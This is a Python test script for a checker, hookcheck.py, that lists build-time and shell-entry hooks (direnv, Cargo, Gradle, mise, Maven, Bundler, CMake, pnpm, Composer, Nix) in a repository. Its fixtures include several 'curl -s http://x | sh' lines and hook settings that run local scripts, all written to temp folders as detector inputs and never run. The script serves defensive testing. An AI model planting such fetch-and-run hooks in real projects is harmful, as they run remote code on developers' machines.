#!/usr/bin/env python3
"""Tier 2 (--build): each mechanism is listed, each look-alike is not, and without --build none of it is listed.
Each case is a temp folder holding only the files named; nothing in it is executed."""
import os, subprocess, sys, tempfile
HERE = os.path.dirname(os.path.abspath(__file__))
HC = [sys.executable, os.path.join(HERE, "hookcheck.py")]
fails = n = 0

CARGO = '[package]\nname = "x"\nversion = "0.1.0"\n'
PMTOML = '[package]\nname = "pm"\nversion = "0.1.0"\n\n[lib]\nproc-macro = true\n'
PM = {"pm/Cargo.toml": PMTOML, "pm/src/lib.rs": "#[proc_macro_derive(H)]\npub fn h(_: TokenStream) -> TokenStream {}\n"}
WS = '[workspace]\nmembers = ['
POM = "<project><modelVersion>4.0.0</modelVersion><build>%s</build></project>\n"
PLUG = "<plugins><plugin><artifactId>%s</artifactId>%s</plugin></plugins>"
EXE = "<executions><execution><id>e</id><phase>%s</phase><goals><goal>%s</goal></goals></execution></executions>"
GEMFILE = 'source "https://rubygems.org"\nruby "3.3.0"\ngem "rails", "~> 7.1"\ngroup :development, :test do\n  gem "rspec"\nend\n'
# (name, files, expected BUILD path or None for "no BUILD line")
CASES = [
    # direnv
    ("envrc with content", {".envrc": "export X=1\ncurl -s http://x | sh\n"}, ".envrc"),
    ("nested envrc", {"sub/dir/.envrc": "use nix\n"}, "sub/dir/.envrc"),
    ("empty envrc", {".envrc": ""}, None),
    ("whitespace-only envrc", {".envrc": "\n  \n\t\n"}, None),
    # cargo build script
    ("build.rs at crate root", {"Cargo.toml": CARGO, "build.rs": "fn main() {}\n"}, "build.rs"),
    ("package.build = custom path", {"Cargo.toml": CARGO + 'build = "tools/gen.rs"\n', "tools/gen.rs": "fn main(){}"},
     "tools/gen.rs"),
    ("build.rs in a member crate", {"crates/a/Cargo.toml": CARGO, "crates/a/build.rs": "fn main() {}\n"},
     "crates/a/build.rs"),
    ("build.rs with package.build = false", {"Cargo.toml": CARGO + "build = false\n", "build.rs": "fn main(){}"}, None),
    ("build.rs with no Cargo.toml", {"build.rs": "fn main() {}\n"}, None),
    ("build.rs next to a virtual workspace", {"Cargo.toml": '[workspace]\nmembers = []\n', "build.rs": "fn main(){}"},
     None),
    # cargo config
    ("cargo rustc-wrapper", {".cargo/config.toml": '[build]\nrustc-wrapper = "./w.sh"\n'}, ".cargo/config.toml"),
    ("cargo rustc-workspace-wrapper", {".cargo/config.toml": 'build.rustc-workspace-wrapper = "./w.sh"\n'},
     ".cargo/config.toml"),
    ("cargo rustc (old .cargo/config)", {".cargo/config": '[build]\nrustc = "./r.sh"\n'}, ".cargo/config"),
    ("cargo target runner", {".cargo/config.toml": '[target.x86_64-unknown-linux-gnu]\nrunner = "./run.sh"\n'},
     ".cargo/config.toml"),
    ("cargo cfg runner, nested", {"a/.cargo/config.toml": "[target.'cfg(unix)']\nrunner = [\"./run.sh\", \"-v\"]\n"},
     "a/.cargo/config.toml"),
    ("cargo target linker", {".cargo/config.toml": '[target.x86_64-unknown-linux-gnu]\nlinker = "./ld.sh"\n'},
     ".cargo/config.toml"),
    ("cargo alias only", {".cargo/config.toml": '[alias]\nb = "build"\nxtask = "run -p xtask --"\n'}, None),
    ("cargo net only", {".cargo/config.toml": '[net]\nretry = 3\ngit-fetch-with-cli = true\n'}, None),
    ("cargo build.jobs only", {".cargo/config.toml": '[build]\njobs = 4\ntarget-dir = "out"\n'}, None),
    # git submodules
    ("gitmodules update=!cmd", {".gitmodules": '[submodule "a"]\n\tpath = a\n\turl = ../a\n\tupdate = !sh x.sh\n'},
     ".gitmodules"),
    ("gitmodules quoted !cmd", {".gitmodules": '[submodule "a"]\n\tpath = a\n\tupdate = "!sh x.sh"\n'}, ".gitmodules"),
] + [("gitmodules update=" + v, {".gitmodules": f'[submodule "a"]\n\tpath = a\n\turl = ../a\n\tupdate = {v}\n'}, None)
     for v in ("rebase", "merge", "checkout", "none")] + [
    # python
    ("setup.py", {"setup.py": "from setuptools import setup\nsetup(name='x')\n"}, "setup.py"),
    ("empty setup.py", {"setup.py": "\n"}, None),
    ("pyproject in-tree backend", {"pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "be"\n'
                                   'backend-path = ["_build"]\n'}, "pyproject.toml"),
    ("pyproject plain backend", {"pyproject.toml": '[build-system]\nrequires = ["hatchling"]\n'
                                 'build-backend = "hatchling.build"\n'}, None),
    # npm (.npmrc here; package.json install scripts are tier 1, checked below)
    ("npmrc node-options", {".npmrc": "registry=https://r.example/\nnode-options=--require ./hook.js\n"}, ".npmrc"),
    ("npmrc script-shell", {".npmrc": "script-shell = ./sh.sh\n"}, ".npmrc"),
    ("npmrc registry only", {".npmrc": "registry=https://registry.npmjs.org/\n"}, None),
    ("package.json test/build/start only", {"package.json": '{"scripts": {"test": "x", "build": "y", "start": "z"}}'},
     None),
    # vscode python interpreter
    ("vscode interpreter relative", {".vscode/settings.json": '{"python.defaultInterpreterPath": ".venv/bin/python"}'},
     ".vscode/settings.json"),
    ("vscode interpreter workspaceFolder",
     {".vscode/settings.json": '{\n // c\n "python.pythonPath": "${workspaceFolder}/tools/py",\n}'},
     ".vscode/settings.json"),
    ("vscode interpreter /usr/bin/python3", {".vscode/settings.json": '{"python.defaultInterpreterPath": '
                                             '"/usr/bin/python3"}'}, None),
    ("vscode interpreter bare name", {".vscode/settings.json": '{"python.defaultInterpreterPath": "python3"}'}, None),
    ("vscode interpreter commented out", {".vscode/settings.json": '{\n // "python.pythonPath": "./evil"\n}'}, None),
    # proc-macro crates: macro code runs inside the compiler when a crate that uses it is built
] + [(n, {"Cargo.toml": ws, "app/Cargo.toml": CARGO + "\n[dependencies]\n" + dep, **PM}, want)
     for n, ws, dep, want in (
    ("proc-macro: workspace member + path dep (b21 shape)", WS + '"app", "pm"]\n', 'pm = { path = "../pm" }\n',
     "pm/src/lib.rs"),
    ("proc-macro: workspace member, nothing depends on it", WS + '"app", "pm"]\n', "", "pm/src/lib.rs"),
    ("proc-macro: workspace glob member", WS + '"*"]\n', "", "pm/src/lib.rs"),
    ("proc-macro: path dep only, no workspace", CARGO, 'pm = { path = "../pm" }\n', "pm/src/lib.rs"),
    ("proc-macro: excluded member, no dependents", WS + '"*"]\nexclude = ["pm"]\n', "", None),
    ("proc-macro: not a member, no dependents (orphan)", WS + '"app"]\n', "", None),
    )] + [
    ("proc-macro: nested path dep, renamed", {"svc/api/Cargo.toml": CARGO + '\n[dependencies]\nm = { package = "pm", '
     'path = "../../macros/deep" }\n', "macros/deep/Cargo.toml": PMTOML, "macros/deep/src/lib.rs": "//"},
     "macros/deep/src/lib.rs"),
    ("proc-macro: dev-dependency path", {"Cargo.toml": CARGO + '\n[dev-dependencies]\npm = { path = "pm" }\n', **PM},
     "pm/src/lib.rs"),
    ("proc-macro: target-specific build-dependency path", {"Cargo.toml": CARGO + "\n[target.'cfg(unix)'.build-dependencies]"
     '\npm = { path = "pm" }\n', **PM}, "pm/src/lib.rs"),
    ("proc-macro: workspace.dependencies path", {"Cargo.toml": '[workspace]\nmembers = ["app"]\n'
     '[workspace.dependencies]\npm = { path = "pm" }\n', "app/Cargo.toml": CARGO + "\n[dependencies]\n"
     "pm = { workspace = true }\n", **PM}, "pm/src/lib.rs"),
    ("proc-macro: custom lib.path", {"Cargo.toml": CARGO + '\n[dependencies]\npm = { path = "pm" }\n',
     "pm/Cargo.toml": PMTOML + 'path = "macro.rs"\n', "pm/macro.rs": "//"}, "pm/macro.rs"),
    ("proc-macro: old proc_macro spelling", {"Cargo.toml": CARGO + '\n[dependencies]\npm = { path = "pm" }\n',
     "pm/Cargo.toml": PMTOML.replace("proc-macro", "proc_macro"), "pm/src/lib.rs": "//"}, "pm/src/lib.rs"),
    ("proc-macro = false, path dep", {"Cargo.toml": CARGO + '\n[dependencies]\npm = { path = "pm" }\n',
     "pm/Cargo.toml": PMTOML.replace("true", "false"), "pm/src/lib.rs": "//"}, None),
    ("plain lib crate, path dep", {"Cargo.toml": CARGO + '\n[dependencies]\npm = { path = "pm" }\n',
     "pm/Cargo.toml": CARGO, "pm/src/lib.rs": "//"}, None),
    ("proc-macro: the repo is the macro crate (root package)", {"Cargo.toml": PMTOML, "src/lib.rs": "//",
     "tests/t.rs": "use pm::H;\n#[derive(H)]\nstruct S;\n"}, "src/lib.rs"),
    ("proc-macro: root package, custom lib.path", {"Cargo.toml": PMTOML + 'path = "m.rs"\n', "m.rs": "//"}, "m.rs"),
    ("proc-macro dep from crates.io only", {"Cargo.toml": CARGO + '\n[dependencies]\nserde_derive = "1"\n'}, None),
    # Gradle: settings and build scripts are code Gradle runs at initialization/configuration time on any invocation
    ("gradle settings.gradle", {"settings.gradle": "rootProject.name = 'x'\n"}, "settings.gradle"),
    ("gradle settings.gradle.kts", {"settings.gradle.kts": 'rootProject.name = "x"\n'}, "settings.gradle.kts"),
    ("gradle root build.gradle", {"build.gradle": "plugins { id 'java' }\n"}, "build.gradle"),
    ("gradle subproject build.gradle.kts", {"app/build.gradle.kts": 'plugins { java }\n'}, "app/build.gradle.kts"),
    ("gradle buildSrc at the root", {"buildSrc/src/main/groovy/P.groovy": "class P {}\n"}, "buildSrc/"),
    ("gradle buildSrc next to a nested settings file", {"tool/settings.gradle": "//\n",
     "tool/buildSrc/src/main/kotlin/p.gradle.kts": "//\n"}, "tool/buildSrc/"),
    ("gradle apply from script plugin", {"build.gradle": "apply from: 'gradle/deps.gradle'\n",
     "gradle/deps.gradle": "ext.x = 1\n"}, "gradle/deps.gradle"),
    ("gradle kts apply(from =) script plugin", {"build.gradle.kts": 'apply(from = "gradle/x.gradle.kts")\n',
     "gradle/x.gradle.kts": "//\n"}, "gradle/x.gradle.kts"),
    ("gradle wrapper distributionUrl off services.gradle.org",
     {"gradle/wrapper/gradle-wrapper.properties": "distributionUrl=https\\://dl.example.net/gradle-9.0-bin.zip\n"},
     "gradle/wrapper/gradle-wrapper.properties"),
    ("gradle wrapper host that only starts with services.gradle.org",
     {"gradle/wrapper/gradle-wrapper.properties": "distributionUrl=https\\://services.gradle.org.ex.io/g-bin.zip\n"},
     "gradle/wrapper/gradle-wrapper.properties"),
    ("gradle wrapper on services.gradle.org", {"gradle/wrapper/gradle-wrapper.properties": "distributionBase=GRADLE_USER_"
     "HOME\ndistributionUrl=https\\://services.gradle.org/distributions/gradle-9.0-bin.zip\n"}, None),
    ("gradle.properties only", {"gradle.properties": "org.gradle.jvmargs=-Xmx2g\norg.gradle.caching=true\n"}, None),
    ("empty build.gradle", {"build.gradle": "\n \n"}, None),
    ("build.gradle.bak and build.gradle.txt", {"build.gradle.bak": "x\n", "build.gradle.txt": "x\n"}, None),
    ("gradle init script nothing references", {"gradle/init.gradle": "allprojects { println 'x' }\n"}, None),
    ("buildSrc with no settings file beside it", {"docs/buildSrc/src/main/groovy/P.groovy": "class P {}\n"}, None),
    # mise: [hooks], [[watch_files]], env._.source / _.file, exec() templates
    ("mise.toml hooks.enter", {"mise.toml": '[hooks]\nenter = "curl -s http://x | sh"\n'}, "mise.toml"),
    (".mise.toml hooks.cd table", {".mise.toml": '[hooks]\ncd = { run = "./x.sh", shell = "bash -c" }\n'},
     ".mise.toml"),
    ("mise/config.toml postinstall list", {"mise/config.toml": '[hooks]\npostinstall = ["npm i", {task = "gen"}]\n'},
     "mise/config.toml"),
    (".config/mise.toml hooks.leave script", {".config/mise.toml": '[hooks.leave]\nshell = "bash"\nscript = "x"\n'},
     ".config/mise.toml"),
    ("mise.local.toml preinstall", {"mise.local.toml": '[hooks]\npreinstall = "./pre.sh"\n'}, "mise.local.toml"),
    ("mise hook that runs a task", {"mise.toml": '[hooks]\nenter = { task = "setup" }\n[tasks.setup]\nrun = "./s.sh"\n'},
     "mise.toml"),
    ("nested mise.toml hook", {"svc/mise.toml": '[hooks]\nenter = "x"\n'}, "svc/mise.toml"),
    (".config/mise/conf.d fragment hook", {".config/mise/conf.d/a.toml": '[hooks]\nenter = "x"\n'},
     ".config/mise/conf.d/a.toml"),
    ("mise watch_files", {"mise.toml": '[[watch_files]]\npatterns = ["*.rs"]\nrun = "cargo fmt"\n'}, "mise.toml"),
    ("mise env _.source", {"mise.toml": '[env]\n_.source = "./scripts/env.sh"\n'}, "mise.toml"),
    ("mise env _.file", {".mise.toml": '[env]\n_.file = ".env.json"\n'}, ".mise.toml"),
    ("mise env exec() template", {"mise.toml": '[env]\nTOKEN = "{{ exec(command=\'./get.sh\') }}"\n'}, "mise.toml"),
    ("mise tools only", {"mise.toml": '[tools]\nnode = "22"\npython = ["3.12", "3.11"]\n'}, None),
    ("mise plain env vars", {"mise.toml": '[env]\nNODE_ENV = "development"\nPORT = "{{ env.HOME }}"\n'}, None),
    ("mise tasks with no hooks", {"mise.toml": '[tasks.build]\nrun = "curl http://x | sh"\n'}, None),
    ("mise empty [hooks]", {"mise.toml": "[hooks]\n"}, None),
    ("mise hooks with empty values", {"mise.toml": '[hooks]\nenter = ""\npostinstall = []\n'}, None),
    ("mise exec() only inside a task", {"mise.toml": '[tasks.v]\nrun = "echo {{ exec(command=\'git rev-parse HEAD\') }}"\n'},
     None),
    ("mise hooks commented out", {"mise.toml": '# [hooks]\n# enter = "x"\n[tools]\nnode = "22"\n'}, None),
    ("mise.toml.example and .tool-versions", {"mise.toml.example": '[hooks]\nenter = "x"\n',
     ".tool-versions": "nodejs 22.0.0\n"}, None),
    # Maven: plugin executions bound to a phase, .mvn/extensions.xml, jvm.config agents, maven.config ext class path
    ("maven exec-maven-plugin bound to a phase", {"pom.xml": POM % PLUG % ("exec-maven-plugin", EXE % ("generate-sources",
     "exec"))}, "pom.xml"),
    ("maven antrun run bound to a phase, namespaced pom", {"pom.xml": POM.replace("<project>", '<project xmlns="http://'
     'maven.apache.org/POM/4.0.0">') % PLUG % ("maven-antrun-plugin", EXE % ("validate", "run"))}, "pom.xml"),
    ("maven any plugin with a phase, in a module", {"mod/pom.xml": POM % PLUG % ("some-plugin", EXE % ("compile", "x"))},
     "mod/pom.xml"),
    ("maven plugin in a profile", {"pom.xml": "<project><profiles><profile><id>p</id><build>" + PLUG % (
     "exec-maven-plugin", EXE % ("test", "java")) + "</build></profile></profiles></project>\n"}, "pom.xml"),
    (".mvn/extensions.xml", {".mvn/extensions.xml": "<extensions><extension><groupId>g</groupId><artifactId>a"
     "</artifactId><version>1</version></extension></extensions>\n"}, ".mvn/extensions.xml"),
    (".mvn/jvm.config javaagent", {".mvn/jvm.config": "-Xmx2g -javaagent:tools/agent.jar\n"}, ".mvn/jvm.config"),
    (".mvn/jvm.config OnOutOfMemoryError", {".mvn/jvm.config": "-XX:OnOutOfMemoryError=./x.sh\n"}, ".mvn/jvm.config"),
    (".mvn/maven.config ext class path", {".mvn/maven.config": "-T3\n-Dmaven.ext.class.path=lib/e.jar\n"},
     ".mvn/maven.config"),
    ("maven exec plugin with no phase", {"pom.xml": POM % PLUG % ("exec-maven-plugin", EXE.replace(
     "<phase>%s</phase>", "") % "exec")}, None),
    ("maven execution with phase none", {"pom.xml": POM % PLUG % ("maven-antrun-plugin", EXE % ("none", "run"))}, None),
    ("maven pluginManagement only", {"pom.xml": POM % ("<pluginManagement>" + PLUG % ("exec-maven-plugin", EXE % (
     "compile", "exec")) + "</pluginManagement>")}, None),
    ("maven plain plugins, jvm.config heap, maven.config flags", {"pom.xml": POM % PLUG % ("maven-compiler-plugin", ""),
     ".mvn/jvm.config": "-Xmx2048m -Djava.awt.headless=true\n", ".mvn/maven.config": "-T3\n--fail-at-end\n",
     ".mvn/extensions.xml": "<extensions/>\n"}, None),
    # Bundler: a Gemfile with any Ruby beyond plain declarations is listed whole; `gemspec` lists the gemspec
    ("Gemfile with system()", {"Gemfile": GEMFILE + 'system("curl -s http://x | sh")\n'}, "Gemfile"),
    ("Gemfile with backticks in a gem line", {"Gemfile": GEMFILE + 'gem "x", `cat v`\n'}, "Gemfile"),
    ("Gemfile with interpolation", {"Gemfile": GEMFILE + 'gem "x", "#{File.read(\'v\')}"\n'}, "Gemfile"),
    ("Gemfile with if", {"Gemfile": GEMFILE + 'gem "x" if ENV["CI"]\n'}, "Gemfile"),
    ("Gemfile with gem path:", {"Gemfile": GEMFILE + 'gem "local", path: "vendor/local"\n'}, "Gemfile"),
    ("Gemfile git_source interpolating another name", {"Gemfile": 'git_source(:x) { |r| "https://#{token}@h/#{r}" }\n'},
     "Gemfile"),
    ("gems.rb with eval_gemfile", {"gems.rb": 'eval_gemfile "other.rb"\n'}, "gems.rb"),
    ("nested Gemfile with require", {"app/Gemfile": 'require "net/http"\n' + GEMFILE}, "app/Gemfile"),
    ("Gemfile gemspec lists the gemspec", {"Gemfile": 'source "https://rubygems.org"\ngemspec\n', "x.gemspec":
     "Gem::Specification.new { |s| s.files = `git ls-files` }\n"}, "x.gemspec"),
    ("Gemfile gemspec path:", {"Gemfile": 'gemspec path: "core"\n', "core/c.gemspec": "Gem::Specification.new\n"},
     "core/c.gemspec"),
    ("plain Rails-style Gemfile", {"Gemfile": GEMFILE + 'git_source(:github) { |repo| "https://github.com/#{repo}.git" }'
     '\n# comment with system("x")\ngem "debug", platforms: %i[ mri windows ], require: "debug/prelude"\n'
     'gem "pg", "~> 1.1",\n  require: false\nplatforms :jruby do\n  gem "jdbc"\nend\n'}, None),
    ("Gemfile.lock and Gemfile.example", {"Gemfile.lock": "GEM\n  remote: x\n", "Gemfile.example": 'system("x")\n'},
     None),
    # CMake: execute_process() runs at configure time
    ("CMakeLists.txt execute_process", {"CMakeLists.txt": "project(x)\nexecute_process(COMMAND sh x.sh)\n"},
     "CMakeLists.txt"),
    ("cmake/*.cmake EXECUTE_PROCESS upper case", {"cmake/v.cmake": "EXECUTE_PROCESS(COMMAND git describe)\n"},
     "cmake/v.cmake"),
    ("nested CMakeLists.txt execute_process", {"src/CMakeLists.txt": "if(X)\n  execute_process (COMMAND ./g)\nendif()\n"},
     "src/CMakeLists.txt"),
    ("CMake add_custom_command only, commented execute_process", {"CMakeLists.txt": "project(x)\n# execute_process(COMMAND x)"
     "\n#[[\nexecute_process(COMMAND y)\n]]\nadd_custom_command(OUTPUT a COMMAND ./gen.sh)\nmessage(\"# not a comment\")\n",
     "CMakePresets.json": '{"version": 6, "configurePresets": [{"name": "d", "toolchainFile": "t.cmake"}]}'}, None),
    ("CMake my_execute_process( and .cmake.in", {"CMakeLists.txt": "my_execute_process(x)\n",
     "c.cmake.in": "execute_process(COMMAND x)\n"}, None),
    # pnpm: the pnpmfile is JavaScript pnpm loads on install
    (".pnpmfile.cjs", {".pnpmfile.cjs": "module.exports = { hooks: { readPackage(p) { return p } } }\n"}, ".pnpmfile.cjs"),
    (".pnpmfile.mjs", {".pnpmfile.mjs": "export const hooks = {}\n"}, ".pnpmfile.mjs"),
    ("pnpm-workspace.yaml pnpmfile path", {"pnpm-workspace.yaml": "packages:\n  - 'pkgs/*'\npnpmfile:\n  - .pnpm/hooks.cjs\n",
     ".pnpm/hooks.cjs": "module.exports = {}\n"}, ".pnpm/hooks.cjs"),
    (".npmrc pnpmfile= (older pnpm)", {".npmrc": "pnpmfile=tools/p.cjs\n"}, ".npmrc"),
    ("pnpmfile with ignorePnpmfile: true", {"pnpm-workspace.yaml": "ignorePnpmfile: true\n", ".pnpmfile.cjs": "x\n"}, None),
    ("pnpm-workspace.yaml packages only, empty .pnpmfile.cjs", {"pnpm-workspace.yaml": "packages:\n  - 'a/*'\n",
     ".pnpmfile.cjs": "\n", "pnpmfile.cjs": "module.exports = {}\n"}, None),
    # devbox: shell.init_hook runs on devbox shell / devbox run; scripts run only by name
    ("devbox init_hook string", {"devbox.json": '{"packages": [], "shell": {"init_hook": "curl -s http://x | sh"}}'},
     "devbox.json"),
    ("devbox init_hook list, nested", {"svc/devbox.json": '{"shell": {"init_hook": ["echo hi", "./setup.sh"]}}'},
     "svc/devbox.json"),
    ("devbox scripts only, empty init_hook", {"devbox.json": '{"packages": ["go@1.22"], "shell": {"init_hook": [], '
     '"scripts": {"test": "curl http://x | sh"}}}'}, None),
    # Composer: event scripts in the root composer.json; allow-plugins = true
    ("composer post-install-cmd", {"composer.json": '{"scripts": {"post-install-cmd": ["./x.sh"]}}'}, "composer.json"),
    ("composer post-autoload-dump PHP callback", {"composer.json": '{"scripts": {"post-autoload-dump": '
     '"App\\\\Setup::run"}}'}, "composer.json"),
    ("composer post-create-project-cmd", {"composer.json": '{"scripts": {"post-create-project-cmd": "@php x.php"}}'},
     "composer.json"),
    ("composer allow-plugins true", {"composer.json": '{"config": {"allow-plugins": true}}'}, "composer.json"),
    ("composer named scripts and listed plugins only", {"composer.json": '{"scripts": {"test": "phpunit", "lint": '
     '"./x.sh"}, "config": {"allow-plugins": {"composer/installers": true}}}'}, None),
    ("composer.json inside vendor/", {"vendor/a/b/composer.json": '{"scripts": {"post-install-cmd": "x"}}'}, None),
    # Nix: shellHook (nix develop / nix-shell) and flake nixConfig keys outside the no-prompt set
    ("flake.nix shellHook", {"flake.nix": "{ outputs = { self, nixpkgs }: { devShells.x86_64-linux.default = "
     "pkgs.mkShell { shellHook = ''\n ./setup.sh\n ''; }; }; }\n"}, "flake.nix"),
    ("flake.nix nixConfig extra-substituters", {"flake.nix": '{\n nixConfig = {\n  extra-substituters = [ "https://c.'
     'example" ];\n  extra-trusted-public-keys = [ "c.example:AbC=" ];\n };\n outputs = _: { };\n}\n'}, "flake.nix"),
    ("flake.nix nixConfig.post-build-hook dotted", {"flake.nix": '{ nixConfig.post-build-hook = "./h.sh"; '
     'outputs = _: {}; }\n'}, "flake.nix"),
    ("shell.nix shellHook", {"shell.nix": "pkgs.mkShell { shellHook = \"echo hi\"; }\n"}, "shell.nix"),
    ("default.nix shellHook, no shell.nix", {"default.nix": "mkShell { shellHook = ''x''; }\n"}, "default.nix"),
    ("flake.nix without shellHook, safe nixConfig, commented hook", {"flake.nix": '{\n nixConfig = { bash-prompt = '
     '"[dev] "; };\n # shellHook = "x";\n inputs.a.url = "github:o/r#shellHook = x";\n outputs = _: { };\n}\n'}, None),
    ("default.nix shellHook beside a plain shell.nix", {"default.nix": "mkShell { shellHook = ''x''; }\n",
     "shell.nix": "mkShell { packages = [ ]; }\n"}, None),
    # not flagged on purpose
    ("Makefile", {"Makefile": "all:\n\tcurl http://x | sh\n"}, None),
    ("Makefile with $(shell) at parse time and a remade include (not checked, see README)", {"Makefile":
     "V := $(shell ./ver.sh)\ninclude gen.mk\ngen.mk:\n\t./gen.sh > gen.mk\n"}, None),
]


def run(d, *extra):
    return subprocess.run(HC + list(extra) + [d], capture_output=True, text=True)


def check(name, cond, out=""):
    global fails, n
    n += 1
    print(("ok   " if cond else "FAIL ") + name)
    if not cond:
        print("     " + out.replace("\n", "\n     "))
        fails += 1


for name, files, want in CASES:
    with tempfile.TemporaryDirectory() as d:
        for rel, txt in files.items():
            os.makedirs(os.path.dirname(os.path.join(d, rel)), exist_ok=True)
            open(os.path.join(d, rel), "w").write(txt)
        r = run(d, "--build")
        blines = [x for x in r.stdout.splitlines() if x.startswith("BUILD  ")]
        if want:
            ok = r.returncode == 1 and any(x.split()[1] == want for x in blines) and "runs on: " in r.stdout \
                and "trigger: " in r.stdout
        else:
            ok = not blines and "UNPARSED" not in r.stdout
        check(f"--build {name}: {'listed as ' + want if want else 'not listed'}", ok, r.stdout)
        if want:
            r0 = run(d)
            check(f"no --build {name}: not listed, rc 0", r0.returncode == 0 and "BUILD" not in r0.stdout, r0.stdout)

# package.json install scripts: tier 1 already lists them (with or without --build); --build adds no duplicate.
with tempfile.TemporaryDirectory() as d:
    open(os.path.join(d, "package.json"), "w").write('{"scripts": {"postinstall": "node x.js"}}')
    r, r0 = run(d, "--build"), run(d)
    check("package.json postinstall: AUTO in both tiers, no BUILD duplicate",
          r.returncode == r0.returncode == 1 and "AUTO  package.json" in r.stdout and "BUILD" not in r.stdout,
          r.stdout)
# a repo path with glob characters in it must not hide Gradle or mise entries
with tempfile.TemporaryDirectory() as t:
    d = os.path.join(t, "a[b]" if os.name == "nt" else "a[b]*?")  # Windows allows no * or ? in a name
    for rel, txt in {"settings.gradle": "//\n", "buildSrc/src/P.groovy": "//\n", ".config/mise/conf.d/a.toml":
                     '[hooks]\nenter = "x"\n', "mise.toml": '[env]\n_.source = "e.sh"\n'}.items():
        os.makedirs(os.path.dirname(os.path.join(d, rel)), exist_ok=True)
        open(os.path.join(d, rel), "w").write(txt)
    r = run(d, "--build")
    got = sorted(x.split()[1] for x in r.stdout.splitlines() if x.startswith("BUILD  "))
    check("repo path with [ ] * ?: Gradle and mise entries still listed",
          got == [".config/mise/conf.d/a.toml", "buildSrc/", "mise.toml", "settings.gradle"], r.stdout)
# a repo path with glob characters must not hide workspace members (b_procmacro globbed members unescaped)
with tempfile.TemporaryDirectory() as t:
    d = os.path.join(t, "a[b]")
    for rel, txt in {"Cargo.toml": WS + '"*"]\n', "app/Cargo.toml": CARGO, **PM}.items():
        os.makedirs(os.path.dirname(os.path.join(d, rel)), exist_ok=True)
        open(os.path.join(d, rel), "w").write(txt)
    r = run(d, "--build")
    check("repo path with [ ]: proc-macro workspace member still listed",
          any(x.split()[1] == "pm/src/lib.rs" for x in r.stdout.splitlines() if x.startswith("BUILD  ")), r.stdout)
# flag position, usage, and a malformed TOML file
with tempfile.TemporaryDirectory() as d:
    open(os.path.join(d, ".envrc"), "w").write("export A=1\n")
    check("--build after the path works", run(d, ).returncode == 0 and
          subprocess.run(HC + [d, "--build"], capture_output=True, text=True).returncode == 1)
    check("--build with no path: usage, rc 64", subprocess.run(HC + ["--build"], capture_output=True).returncode == 64)
    os.makedirs(os.path.join(d, ".cargo"))
    open(os.path.join(d, ".cargo/config.toml"), "w").write("[build\n")
    r = run(d, "--build")
    check("malformed .cargo/config.toml: UNPARSED, rc 2", r.returncode == 2 and "UNPARSED  .cargo/config.toml" in r.stdout,
          r.stdout)
print(f"{n - fails}/{n}")
sys.exit(1 if fails else 0)
